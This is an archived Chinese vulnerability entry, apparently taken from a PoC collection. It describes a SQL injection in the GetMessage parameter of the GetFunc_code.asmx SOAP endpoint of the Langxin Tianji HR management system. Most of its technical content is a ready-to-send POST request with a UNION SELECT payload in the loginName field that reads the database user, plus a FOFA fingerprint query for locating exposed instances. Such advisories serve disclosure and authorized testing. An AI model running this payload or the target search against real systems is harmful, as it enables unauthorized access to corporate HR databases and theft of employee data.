---
title: 朗新天霁人力资源管理系统GetMessage存在sql注入漏洞
cve: ''
severity: 中危
type: SQL注入
vendor: ''
product: 朗新天霁人力资源管理系统GetMessage
published: '2024-08-22'
poc: Public
language: http
source: https://www.ddpoc.com/DVB-2024-8044.html
biupoc_url: https://poc.biu.life/ti/t5x9rnO7-B7WkNYf1oCfKk60MjYwePoSvo3vJYlRLbnWDHnX6kB-W7vqeyqF1F1MQlVs1qYybDdHragXuzxV_Ug1nVkprZvfkUXxdypcCECaV0eqLuPEe-3aXd0D6g
references: []
---

# 朗新天霁人力资源管理系统GetMessage存在sql注入漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/t5x9rnO7-B7WkNYf1oCfKk60MjYwePoSvo3vJYlRLbnWDHnX6kB-W7vqeyqF1F1MQlVs1qYybDdHragXuzxV_Ug1nVkprZvfkUXxdypcCECaV0eqLuPEe-3aXd0D6g) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：SQL注入
- **影响产品**：朗新天霁人力资源管理系统GetMessage
- **收录日期**：2024-08-22
- **PoC 状态**：Public

## 描述

朗新天霁从事人力资源管理系统26年,是专业的e-HR系统供应商之一,致力于为各个企业提供优质的人力资源管理软件、人才管理系统、招聘管理系统、绩效考核系统、薪资管理系统等。朗新天霁人力资源管理系统GetFunc_code.asmx接口参数GetMessage 存在SQL注入漏洞，导致数据泄露。

## PoC

```http
## 朗新天霁人力资源管理系统GetMessage存在sql注入漏洞



朗新天霁人力资源管理系统GetFunc_code.asmx接口参数 GetMessage 存在SQL注入漏洞，导致数据泄露。



## fofa



```

body="人力资源管理系统" && body="Silverlight"

```



## poc



```

POST /ws/GetFunc_code.asmx HTTP/1.1

Host: 

Content-Type: text/xml; charset=utf-8

Content-Length: length

SOAPAction: "http://tempuri.org/GetMessage"



<?xml version="1.0" encoding="utf-8"?>

<soap:Envelope xmlns:xsi="http://www.w3.org/2001/XMLSchema-instance" xmlns:xsd="http://www.w3.org/2001/XMLSchema" xmlns:soap="http://schemas.xmlsoap.org/soap/envelope/">

  <soap:Body>

    <GetMessage xmlns="http://tempuri.org/">

      <loginName>1' UNION ALL SELECT ISNULL(CAST(SYSTEM_USER AS NVARCHAR(4000)),CHAR(32))-- Bthm</loginName>

    </GetMessage>

  </soap:Body>

</soap:Envelope>

```



![image-20240702222843669](https://sydgz2-1310358933.cos.ap-guangzhou.myqcloud.com/pic/202407022228746.png)
```

独立文件：[`pocs/2024/2024_朗新天霁人力资源管理系统getmessage存在sql注入漏洞.http`](../../pocs/2024/2024_朗新天霁人力资源管理系统getmessage存在sql注入漏洞.http)


## 参考链接

- 来源：https://www.ddpoc.com/DVB-2024-8044.html
- 无
